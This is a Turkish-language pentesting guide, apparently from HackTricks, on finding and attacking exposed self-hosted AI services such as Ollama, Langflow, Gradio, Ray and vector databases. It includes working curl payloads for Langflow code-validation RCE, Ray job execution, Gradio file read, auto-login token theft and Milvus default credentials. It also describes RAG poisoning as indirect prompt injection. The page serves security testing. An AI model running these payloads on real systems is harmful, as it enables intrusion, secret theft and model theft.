# <span class="translation-source-anchor" id="exposed-self-hosted-ai-services"></span>Açıkta Kalan Kendi Barındırdığı Yapay Zekâ Hizmetleri

{{#include ../banners/hacktricks-training.md}}

Yapay zekâ özellikleri geliştiren ekipler genellikle kendi model çalıştırıcılarını, aracı oluşturucularını, demo arayüzlerini, işlem kümelerini ve vektör veritabanlarını çalıştırır. Bu araçların çoğu bir dizüstü bilgisayar veya kapalı bir laboratuvar ağı için tasarlandığından, varsayılan olarak **kimlik doğrulaması yoktur** ya da kimlik doğrulamayı atlayan bir seçenek etkin olarak sunulur. Böyle bir hizmet saldırgan tarafından erişilebilir olduğunda, etkisi genellikle şu gruplardan birine girer:

- GPU'ların ve modellerin ücretsiz kullanımı ve özel modellerin çalınması.
- İstemlerin, belgelerin ve gömmelerin sızdırılması.
- İşlem ortamındaki gizli bilgilerin sızdırılması (LLM sağlayıcı anahtarları, bulut kimlik bilgileri).
- Kod yürütme; çünkü bu API'lerin bazıları **özellik olarak** kod çalıştırır.

Bu sayfada, bu hizmetleri nasıl bulacağınız ve her API türünde neleri test edeceğiniz açıklanır. Kendi sunucunuzda barındırdığınız bir çıkarım sunucusunu sağlamlaştırma ve llama.cpp `/slots` sızıntısı hakkında bilgi için [kendi sunucunuzda barındırılan LLM çıkarımını sağlamlaştırma](AI-Self-Hosted-LLM-Inference-Hardening.md#prompt-leakage-via-debug-and-monitoring-endpoints) sayfasına bakın. Kötü amaçlı model dosyaları için [AI Modellerinde RCE](AI-Models-RCE.md) sayfasına bakın.

## <span class="translation-source-anchor" id="fingerprinting"></span>Parmak İzi Tespiti

Bu istekleri kimlik bilgisi olmadan gönderin. Beklenen alanları içeren bir JSON yanıtı ürünü ve çoğu zaman sürümünü belirler; bu da aşağıdaki kontrollerden hangilerinin geçerli olduğunu gösterir. Bağlantı noktaları, belgelenmiş varsayılanlar veya resmî çalıştırma örneklerinde kullanılan bağlantı noktalarıdır.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

| Ürün | Yaygın bağlantı noktası | Kimlik doğrulamasız istek | Ürünü belirleyen özellik |
| --- | --- | --- | --- |
| Ollama | 11434 | `GET /api/version`, `GET /api/tags` | Sürüm JSON'u, yerel modellerin listesi |
| Langflow | 7860 | `GET /api/v1/version` | Langflow sürüm JSON'u |
| Gradio | 7860 | `GET /config` | Gradio sürümünü ve bileşen kimliklerini içeren uygulama yapılandırması |
| Ray kontrol paneli | 8265 | `GET /api/version`, `GET /api/jobs/` | `ray_version`, gönderilmiş işlerin listesi |
| Chroma | 8000 | `GET /api/v2/heartbeat`, `GET /api/v2/version` | Heartbeat değeri, Chroma sürümü |
| Qdrant | 6333 | `GET /`, `GET /collections` | Qdrant sürümü, koleksiyon listesi |
| Weaviate | - | `GET /v1/meta`, `GET /v1/schema` | Weaviate sürümü, sınıflar |
| Milvus | 19530 | `POST /v2/vectordb/collections/list` | Koleksiyon listesi veya kimlik doğrulama hatası |

Bu hizmetler çoğunlukla bir yol öneki altında ters proxy arkasında da yayımlanır (örneğin `/ollama/` veya `/ray/`); bu nedenle JavaScript paketlerinde ya da API belgelerinde bulduğunuz tüm önekleri kullanarak istekleri yineleyin.

## <span class="translation-source-anchor" id="unauthenticated-inference-and-model-management-apis"></span>Kimlik doğrulaması olmayan çıkarım ve model yönetimi API'leri

Model çalıştırıcıları genellikle çıkarım rotalarını yönetim rotalarıyla birleştiren tek bir REST API sunar. Ollama buna iyi bir örnektir. Yerleşik kimlik doğrulaması yoktur ve varsayılan olarak `127.0.0.1:11434` adresine bağlanır; bağlama adresini ise `OLLAMA_HOST` değiştirir.<sup>[[1]](#references)[[15]](#references)</sup> Resmî Docker imajı, kapsayıcının içinde `OLLAMA_HOST=0.0.0.0:11434` ayarını yapar, `EXPOSE 11434` yönergesini bildirir ve `USER` yönergesi içermez; dolayısıyla sunucu kapsayıcıda root olarak çalışır.<sup>[[16]](#references)</sup> `EXPOSE`, bağlantı noktasını ana makinede yayımlamaz; bu nedenle ana makineden erişilebilirlik dağıtım yapılandırmasına bağlıdır. Belgelerde verilen `docker run` komutları `-p 11434:11434` kullanır ve Docker, ana makine IP'si belirtilmediği sürece bu tür eşlemeleri ana makinenin tüm ağ arayüzlerinde yayımlar.<sup>[[17]](#references)[[18]](#references)</sup>

Her rota grubunun saldırgana sağladıkları:<sup>[[2]](#references)</sup>

| Rotalar | Kimlik doğrulaması olmadığında etkisi |
| --- | --- |
| `GET /api/tags`, `GET /api/ps` | Özel, özel amaçlı modeller de dahil olmak üzere yerel ve yüklenmiş modellerin listesi |
| `POST /api/show` | Modelfile, şablon ve **sistem istemi** dahil model ayrıntıları |
| `POST /api/generate`, `/api/chat`, `/api/embed` | Kurbanın donanımında ücretsiz çıkarım |
| `POST /api/pull`, `/api/push` | Sunucunun saldırganın seçtiği bir kayıt defterinden model indirmesini veya oraya model yüklemesini sağlama |
| `POST /api/create`, `/api/copy`, `DELETE /api/delete` | Model oluşturma, üzerine yazma veya silme |

```bash
curl -s http://target:11434/api/tags
curl -s http://target:11434/api/show -d '{"model":"<name from /api/tags>"}'
# Outbound fetch to a registry you control: only look for the callback
curl -s http://target:11434/api/pull -d '{"model":"<your-host>/library/test:latest","insecure":true}'
```

Kimlik bilgileri olmadan döndürülen bir model listesi, maruziyeti kanıtlamak için zaten yeterlidir. Özel modellerde genellikle `/api/show` içinde dahili bir sistem istemi bulunur. Sunucunuza doğru bir çekme isteği, sunucunun saldırganın seçtiği kayıt depolarından manifestleri aldığını kanıtlar. Kendi kayıt deponuza doğru bir `/api/push` isteği, bu açığı model hırsızlığına dönüştürür. Gerçek hedeflerde oluşturma veya silme rotalarını çağırmayın.

Kayıt deposundan çekme işlemleri aynı zamanda bir ayrıştırıcı saldırı yüzeyidir; çünkü sunucu blob'ları uzak manifestteki değerleri kullanarak depolar. Probllama'da (CVE-2024-37032, Ollama 0.1.34 sürümünde düzeltildi) manifestteki `digest` değeri doğrulanmadan dosya adı olarak kullanılıyordu. Bu nedenle kötü amaçlı bir kayıt deposu, `../` dizilerini kullanarak blob dizininin dışına dosya yazabiliyordu. Özeti yerel bir dosyayı gösteren hazırlanmış bir manifesti göndermek, bu dosyayı saldırganın kayıt deposuna sızdırıyordu. Sunucunun root olarak çalıştığı Docker'da Wiz, paylaşılan bir kitaplık yazıp bunu `/etc/ld.so.preload` dosyasına ekleyerek RCE elde etti, ardından yeni bir sürecin bu kitaplığı yüklemesi için `/api/chat` çağrısı yaptı.<sup>[[15]](#references)</sup> Bir çalıştırıcı rastgele kayıt depolarından çekme yapabiliyorsa, manifest alanlarını yola nasıl dönüştürdüğünü kontrol edin.

## <span class="translation-source-anchor" id="apis-that-execute-code-by-design"></span>Tasarımı gereği kod yürüten API'ler

İlgili: [Flowise'ın istek başına iş akışı kodu geçersiz kılmaları](../pentesting-web/server-side-javascript-injection.md#per-request-workflow-code-overrides-flowise).

### <span class="translation-source-anchor" id="job-submission-apis"></span>İş gönderme API'leri

Dağıtık hesaplama çerçeveleri, kod yürütmeyi temel özellikleri olarak görür. Kontrol paneli bağlantı noktasındaki (8265) Ray Jobs API'si, bir `entrypoint` kabuk komutunu kabul eder ve bunu kümede çalıştırır.<sup>[[19]](#references)</sup> Oligo ShadowRay araştırması, Jobs API'sinin kimlik doğrulaması olmadığını ve kontrol panelinin `0.0.0.0` adresine bağlandığını bildiriyor. Eşleşen CVE-2023-48022 tartışmalıdır; çünkü Ray yalnızca denetimli bir ağ içinde çalıştırılmayı bekler.<sup>[[20]](#references)</sup> Ray, 2.52.0 sürümünde isteğe bağlı belirteç kimlik doğrulamasını (`RAY_AUTH_MODE=token`) ekledi. Ray 2.59, `ray.init()` ile başlatılan yerel kümelerde bunu varsayılan olarak etkinleştirir; kullanılabilir bir belirteç olmadan `ray start --head` komutu hâlâ kimlik doğrulamasız başlayabilir. Ray, 2.61 sürümü için varsayılan kimlik doğrulamasının daha geniş kapsamlı olarak devreye alınacağını belgeliyor; bu nedenle kontrol panelinin herkese açık olduğunu varsaymak yerine dağıtılan sürümü ve başlatma yöntemini kontrol edin.<sup>[[21]](#references)</sup>

```bash
curl -s http://target:8265/api/version
curl -s http://target:8265/api/jobs/   # existing entrypoints often contain secrets
# Only if the scope allows code execution: DNS callback as proof
curl -s -X POST http://target:8265/api/jobs/ -H 'Content-Type: application/json' \
  -d '{"entrypoint":"nslookup <oast-host>","runtime_env":{}}'
```

Bu tür kontrol panellerinde, eski sürümlerde incelenmeye değer yardımcı rotalar da bulunur. Ray 2.8.1'den önce `/log_proxy?url=` her türlü HTTP(S) URL'sini getiriyordu (bulut meta verilerine SSRF) ve `/api/v0/logs/file` rastgele bir `filename` yolunu kabul ediyordu; ikisinde de kimlik doğrulaması yoktu.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="code-validation-endpoints-that-run-function-definitions"></span>İşlev tanımlarını çalıştıran kod “doğrulama” uç noktaları

Özel Python bileşenlerini kabul eden aracı oluşturucular, kodu bazen `ast` ile ayrıştırıp yalnızca işlev tanımlarını `exec()` ile çalıştırarak “doğrular”. Bu güvenli değildir. Python, **işlev tanımlanırken dekoratörleri ve varsayılan bağımsız değişken değerlerini değerlendirir**; dolayısıyla işlev gövdesi hiç çalıştırılmasa bile buraya yerleştirilen kod yürütülür. Langflow'un `POST /api/v1/validate/code` uç noktası bu şekilde çalışıyordu ve 1.3.0 öncesinde kimlik doğrulaması yoktu (CVE-2025-3248). Komut çıktısını içeren bir istisna oluşturmak, uç noktanın çıktıyı yanıtta döndürmesini sağlar:<sup>[[22]](#references)</sup>

```bash
# Decorator variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code": "@exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")\ndef foo():\n  pass"}'
# Default-argument variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code":"def foo(cmd=exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")):\n  pass"}'
```

Bu örüntü açısından kullanıcı kodunu derleyen, lint denetiminden geçiren veya “kontrol eden” tüm uç noktaları sınayın ve kanıt olarak bir DNS geri çağrısı kullanmayı tercih edin.

#### <span class="translation-source-anchor" id="recover-encrypted-langflow-variables"></span>Langflow’un şifrelenmiş değişkenlerini kurtarma

Langflow sürecinde kod yürütme elde ettikten sonra, veritabanını ve örneğe ait gizli anahtarı `LANGFLOW_SECRET_KEY` ortam değişkeninde veya oluşturulan `secret_key` dosyasında arayın.<sup>[[34]](#references)[[37]](#references)</sup> Dosya bildirilen bir kapsayıcıda `/app/data/.cache/langflow/secret_key` konumunda bulundu; ancak her iki yol da dağıtıma bağlıdır.<sup>[[34]](#references)</sup> Langflow, `Credential` türündeki satırları `variable` tablosunda Fernet ile şifreler.<sup>[[34]](#references)[[36]](#references)</sup> Bu satırları sorgulayın ve saklanan her bir sırrın sahibini belirlemek için `user_id` değerini kullanın.<sup>[[37]](#references)</sup>

```sql
SELECT name, user_id, value FROM variable WHERE type = 'Credential';
```

Doğrudan örnek gizli anahtarını Fernet’e vermek yerine, yüklü Langflow sürümünün şifre çözme yardımcı işlevini kullanın.<sup>[[34]](#references)[[35]](#references)</sup> 1.10.0 sürümüne kadar, kısa gizli anahtarlar (32 karakterden az) Python `random` modülünü tohumlayarak Fernet anahtarı üretiyordu. 1.10.1 sürümünden itibaren yeni şifreleme, anahtarı SHA-256 ile türetirken `get_fernet_for_decryption()`, eski anahtar geri dönüş mekanizmasıyla daha eski şifreli verileri okumaya devam edebilir.<sup>[[34]](#references)[[35]](#references)</sup> Daha uzun gizli anahtarlar ayrı bir base64 dolgu dalını kullanır, dolayısıyla doğru türetme yöntemi hem anahtar uzunluğuna hem de sürüme bağlıdır.<sup>[[34]](#references)[[35]](#references)</sup> Aynı kapsayıcıdan sonraki erişimler için [çalışma zamanı soketi maruziyeti](../linux-hardening/containers-namespaces/container-security/runtime-api-and-daemon-exposure.md) ve [bulut örneği meta verileri](../linux-hardening/post-exploitation/cloud-instance-metadata.md) konularına bakın.

### <span class="translation-source-anchor" id="auto-login-and-default-superuser-token-routes"></span>Otomatik giriş ve varsayılan süper kullanıcı belirteci rotaları

Tek kullanıcılı araçlar genellikle her ziyaretçiyi yönetici olarak oturum açtıran bir kısayolla birlikte gelir. Langflow'da `AUTO_LOGIN` etkinleştirildiğinde, `GET /api/v1/auto_login` herhangi bir çağırana varsayılan süper kullanıcı için belirteçler döndürür. Devre dışı bırakıldığında rota `Auto login is disabled.` yanıtını verir.<sup>[[23]](#references)</sup> Langflow OSS 1.0.0 ile 1.10.0 sürümleri arasında varsayılan olarak etkin durumdaydı (CVE-2026-9103). Yukarıdaki kimlik doğrulamalı kod doğrulama rotasıyla birlikte kullanılması, kimlik doğrulaması gerektirmeyen RCE'yi yeniden mümkün kılar (CVE-2026-9198, Harish Kolla tarafından bildirildi).<sup>[[24]](#references)[[25]](#references)[[33]](#references)</sup> Güncel resmî sürüm paketlerinde ve Docker imajlarında otomatik giriş devre dışıdır ve süper kullanıcı parolası gereklidir; ancak geliştirme dallarında açık kalır.<sup>[[3]](#references)</sup>

```bash
TOKEN=$(curl -s http://target:7860/api/v1/auto_login | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" http://target:7860/api/v1/users/whoami
```

Kod çalıştırma olanağı olmasa bile süper kullanıcı belirteci, tüm akışlara ve depolanan sağlayıcı kimlik bilgilerine erişim verir. Otomatik testlerde ilgili bir ön koşul denetimi için [Web Black-Box AI Pentester Bots](Web-Black-Box-AI-Pentester-Bots.md) sayfasına bakın.

## <span class="translation-source-anchor" id="file-serving-and-rpc-routes-in-ml-demo-uis"></span>ML demo arayüzlerindeki dosya sunma ve RPC rotaları

ML demo çerçeveleri, yüklenen ve oluşturulan dosyaları genel bir rota üzerinden sunar ve ön yüzün sunucu tarafındaki bileşen yardımcılarını çağırmasına izin verir. Gradio bunun için `/config`, `/upload` ve `/file=<path>` öğelerini kullanıma sunar.<sup>[[5]](#references)</sup> Benzer herhangi bir çerçevede test edilmeye değer iki örüntü vardır:

- **Yükleme alt dizininden dizin geçişi:** Dosya rotası yalnızca yolun geçici klasörün içinde başladığını denetliyorsa, bir alt dizin oluşturmak için dosya yükleyin; ardından `../` veya `%2e%2e%2f` kullanarak bu dizinin dışına çıkın. Gradio 4.0 ile 4.10 sürümleri bu şekilde savunmasızdı (CVE-2023-51449).<sup>[[26]](#references)[[27]](#references)</sup> İstemcinin yolu normalleştirmemesi için isteği `curl --path-as-is` ile gönderin.
- **İstediğiniz yöntemin çağrılması:** Kullanıcı girdisiyle `getattr(component, fn_name)` çağıran bir uç nokta, saldırganın dahili yardımcıları çağırmasına olanak tanır. 4.13.0 öncesinde Gradio'nun `/component_server` uç noktası bunu yapıyordu. 4.3 ile 4.12 sürümleri arasında `move_resource_to_block_cache` herhangi bir yerel dosyayı önbelleğe kopyalayabiliyordu; dosya daha sonra `/file=` üzerinden indirilebiliyordu. 3.47 ile 3.50.2 sürümleri arasında diğer yardımcılar dosya okuma ve tam yanıt gövdeli SSRF olanağı sağlıyordu.<sup>[[26]](#references)[[28]](#references)</sup> Düzeltilmiş bir sunucu, sunucu işlevi olarak işaretlenmeyen yardımcılar için `Function not found.` yanıtını verir.<sup>[[28]](#references)</sup>

```bash
curl -s http://target:7860/config | jq '.components[].id'
curl -s http://target:7860/component_server -H 'Content-Type: application/json' \
  -d '{"component_id":"1","data":"/etc/hostname","fn_name":"move_resource_to_block_cache","session_hash":"aaa"}'
curl -s 'http://target:7860/file=<returned_path>'
```

Hugging Face Spaces'te Space gizli değerleri ortam değişkenleridir; bu nedenle en değerli dosya `/proc/self/environ` olur. Horizon3 bu dosyayı HTTP `Range` başlığıyla okudu.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="vector-databases-used-by-rag"></span>RAG tarafından kullanılan vektör veritabanları

RAG, özgün belgelerin parçalarını, bu parçaların gömmelerini ve üst verilerini bir vektör veritabanında depolar; asistan da en üstteki sonuçları istemine ekler. Bu nedenle okuma erişimi, **özel belgelerin düz metnini** açığa çıkarır. Yazma erişimi, saldırganın daha sonra diğer kullanıcıların istemlerine getirilecek parçalar eklemesine olanak tanır; bu da kalıcı dolaylı istem enjeksiyonudur (bkz. [AI Prompts](AI-Prompts.md#third-party-or-indirect-prompt-injection)).

Kendi sunucunuzda barındırdığınız vektör veritabanlarında kimlik doğrulamanın yapılandırılıp yapılandırılmadığını veya anonim erişimin etkin olup olmadığını kontrol edin:

- **Qdrant**: Kendi dağıtımınızı yaptığınız örnekler, tüm arayüzleri kimlik doğrulaması olmadan dinler. Yapılandırıldığında anahtar, `api-key` başlığına veya `Authorization: Bearer` olarak eklenir. Salt okunur ve koleksiyon başına anahtarlar bulunabilir.<sup>[[11]](#references)</sup>
- **Chroma**: Kimlik doğrulama varsayılan olarak devre dışıdır. Belirteç kimlik doğrulaması için `Authorization` veya `X-Chroma-Token` kullanılır.<sup>[[29]](#references)</sup>
- **Weaviate**: Anonim erişim etkin olduğunda kimlik bilgisi olmadan yapılan isteklerin kimliği `user: anonymous` olarak doğrulanır ve bu kullanıcıya tanınan izinler uygulanır.<sup>[[30]](#references)</sup>
- **Milvus**: `common.security.authorizationEnabled` değeri `true` olmadıkça kimlik doğrulama kapalıdır. Etkin olduğunda, varsayılan `root` kullanıcısının parolası `Milvus`'tur ve belirteç biçimi `username:password` şeklindedir.<sup>[[31]](#references)[[14]](#references)</sup>

Kimlik bilgileri olmadan özel veriler içeren bir yanıt alınması, verilerin açığa çıktığını gösterir. Kimlik doğrulamanın etkin olduğu durumlarda, değiştirilmemiş varsayılan hesabı ayrıca değerlendirin:<sup>[[12]](#references)[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
curl -s http://target:6333/collections
curl -s -X POST http://target:6333/collections/<name>/points/scroll -H 'Content-Type: application/json' -d '{"limit":3,"with_payload":true}'
curl -s http://target:8000/api/v2/tenants/default_tenant/databases/default_database/collections
curl -s 'http://target:<weaviate-port>/v1/objects?limit=3'
curl -s -X POST http://target:19530/v2/vectordb/collections/list -H 'Authorization: Bearer root:Milvus' -H 'Content-Type: application/json' -d '{}'
```

Yüklerin belge metni, kullanıcı tanımlayıcıları veya kiracı adları içerip içermediğini kontrol edin. Üretim verilerini kirletmeden yazma erişimini göstermek için, kapsam izin veriyorsa, adı açıkça belirtilmiş boş bir koleksiyon oluşturup hemen silin.

Bu sunucularda kimlik doğrulama da çok geç gerçekleşebilir. Chroma'nın Python FastAPI sunucusunda (1.0.0'dan en az 1.5.8'e kadar, CVE-2026-45829), koleksiyon oluşturma rotası, kimlik doğrulama denetiminden önce istemcinin sağladığı gömme işlevini oluşturuyordu. `trust_remote_code: true` içeren ve saldırganın kontrolündeki bir Hugging Face modeline başvuran yapılandırma, istek reddedilse bile saldırganın kodunu çalıştırıyordu. Rust ön yüzü etkilenmedi.<sup>[[32]](#references)</sup> Bir istek model veya eklenti yapılandırması taşıdığında, kimlik bilgileri olmadan test edin ve model deponuza giden bir dış istek olup olmadığını izleyin.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Ollama SSS](https://github.com/ollama/ollama/blob/main/docs/faq.mdx)
- [2] [Ollama API belgeleri](https://github.com/ollama/ollama/blob/main/docs/api.md)
- [3] [Langflow README dosyası](https://github.com/langflow-ai/langflow/blob/main/README.md)
- [4] [Langflow kaynak kodu - API v1 uç noktaları](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/endpoints.py)
- [5] [Gradio kaynak kodu - routes.py](https://github.com/gradio-app/gradio/blob/main/gradio/routes.py)
- [6] [Gradio kaynak kodu - http_server.py](https://github.com/gradio-app/gradio/blob/main/gradio/http_server.py)
- [7] [Ray kaynak kodu - job_head.py](https://github.com/ray-project/ray/blob/master/python/ray/dashboard/modules/job/job_head.py)
- [8] [Bishop Fox - Ray, 2.6.3 ve 2.8.0 sürümleri](https://bishopfox.com/blog/ray-versions-2-6-3-2-8-0)
- [9] [Chroma kaynak kodu - Python istemci varsayılanları](https://github.com/chroma-core/chroma/blob/main/chromadb/__init__.py)
- [10] [Chroma kaynak kodu - FastAPI sunucu rotaları](https://github.com/chroma-core/chroma/blob/main/chromadb/server/fastapi/__init__.py)
- [11] [Qdrant - Güvenlik](https://qdrant.tech/documentation/security/)
- [12] [Qdrant OpenAPI belirtimi](https://github.com/qdrant/qdrant/blob/master/docs/redoc/master/openapi.json)
- [13] [Weaviate OpenAPI belirtimi](https://github.com/weaviate/weaviate/blob/main/openapi-specs/schema.json)
- [14] [Milvus - Milvus Sunucusuna Bağlanma](https://milvus.io/docs/connect-to-milvus-server.md)
- [15] [Wiz - Probllama: Ollama'da Uzaktan Kod Yürütme Güvenlik Açığı (CVE-2024-37032)](https://www.wiz.io/blog/probllama-ollama-vulnerability-cve-2024-37032)
- [16] [Ollama Dockerfile dosyası](https://github.com/ollama/ollama/blob/main/Dockerfile)
- [17] [Ollama Docker belgeleri](https://github.com/ollama/ollama/blob/main/docs/docker.mdx)
- [18] [Docker - Publishing and exposing ports](https://docs.docker.com/get-started/docker-concepts/running-containers/publishing-ports/)
- [19] [Ray İşleri REST API'si](https://docs.ray.io/en/latest/cluster/running-applications/job-submission/rest.html)
- [20] [Oligo - ShadowRay: Yapay Zekâ İş Yüklerini Hedef Alan ve Gerçek Dünyada İstismar Edilen Bilinen İlk Saldırı Kampanyası](https://www.oligo.security/blog/shadowray-attack-ai-workloads-actively-exploited-in-the-wild)
- [21] [Ray belirteci kimlik doğrulaması](https://docs.ray.io/en/latest/ray-security/token-auth.html)
- [22] [Horizon3.ai - Her Hızda Güvensiz: Langflow AI'da Yetkisiz Uzaktan Kod Çalıştırma için Python Exec'in Kötüye Kullanılması](https://horizon3.ai/attack-research/disclosures/unsafe-at-any-speed-abusing-python-exec-for-unauth-rce-in-langflow-ai/)
- [23] [Langflow kaynak kodu - giriş yönlendiricisi](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/login.py)
- [24] [NVD - CVE-2026-9103](https://nvd.nist.gov/vuln/detail/CVE-2026-9103)
- [25] [NVD - CVE-2026-9198](https://nvd.nist.gov/vuln/detail/CVE-2026-9198)
- [26] [Horizon3.ai - Hugging Face Spaces'teki Gizli Bilgileri Çalmak için Gradio'daki Dosya Okuma Güvenlik Açıklarından Yararlanma](https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/)
- [27] [Gradio güvenlik duyurusu GHSA-6qm2-wpxq-7qh2](https://github.com/gradio-app/gradio/security/advisories/GHSA-6qm2-wpxq-7qh2)
- [28] [Gradio `/component_server` düzeltme işlemesi](https://github.com/gradio-app/gradio/commit/24a583688046867ca8b8b02959c441818bdb34a2)
- [29] [Chroma Cookbook - Chroma yerel kimlik doğrulaması](https://cookbook.chromadb.dev/security/legacy-auth/)
- [30] [Weaviate - Kimlik doğrulama](https://docs.weaviate.io/weaviate/configuration/authentication)
- [31] [Milvus - Kullanıcı Erişimini Doğrulama](https://milvus.io/docs/authenticate.md)
- [32] [HiddenLayer - Ön Kimlik Doğrulama Olmadan Sunulan ChromaToast](https://www.hiddenlayer.com/research/chromatoast-served-pre-auth)
- [33] [IBM Güvenlik Bülteni - Otomatik Oturum Açma Atlatma ve Kod Doğrulama Yoluyla Kimlik Doğrulaması Gerektirmeyen Uzaktan Kod Çalıştırma (CVE-2026-9198)](https://www.ibm.com/support/pages/node/7278927)
- [34] [Langflow güvenlik bildirimi — zayıf Fernet anahtarı türetme ve kimlik bilgilerinin kurtarılması](https://github.com/langflow-ai/langflow/security/advisories/GHSA-jxw3-mjmx-3pqm)
- [35] [Langflow kimlik doğrulama anahtarı türetme ve şifre çözme kaynağı](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/auth/utils.py)
- [36] [Langflow değişken depolama kaynağı](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/variable/service.py)
- [37] [VulnCheck — Aynı saldırgan, farklı kapı](https://www.vulncheck.com/blog/microsoft-secret-hunter)
